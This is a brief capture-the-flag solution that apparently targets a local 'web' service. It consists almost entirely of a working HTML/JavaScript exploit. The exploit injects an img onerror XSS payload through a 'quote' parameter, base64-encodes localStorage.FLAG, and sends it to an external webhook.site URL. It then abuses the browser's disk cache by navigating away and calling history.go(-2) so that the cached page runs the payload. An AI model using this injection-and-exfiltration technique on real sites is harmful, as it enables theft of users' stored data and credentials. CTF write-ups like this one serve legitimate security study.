# solution

We just need to abuse the disk cache when calling history.back() on navigation.

```html
<script>
var host = "web"
var w = window.open(`http://${host}:5000/`);

setTimeout(a, 3000);
setTimeout(b, 6000);
setTimeout(c, 9000);

function a() {
w.location.href="http://" + host + ":5000/test?quote=<img src=x onerror=fetch(`https://webhook.site/0026365b-2327-4606-ab91-baab15c48c8d/${btoa(localStorage.FLAG)}`)>";
}

function b() {
w.location.href='http://webhook.site/aaa';
}
function c() {
w.history.go(-2);
}
</script>
```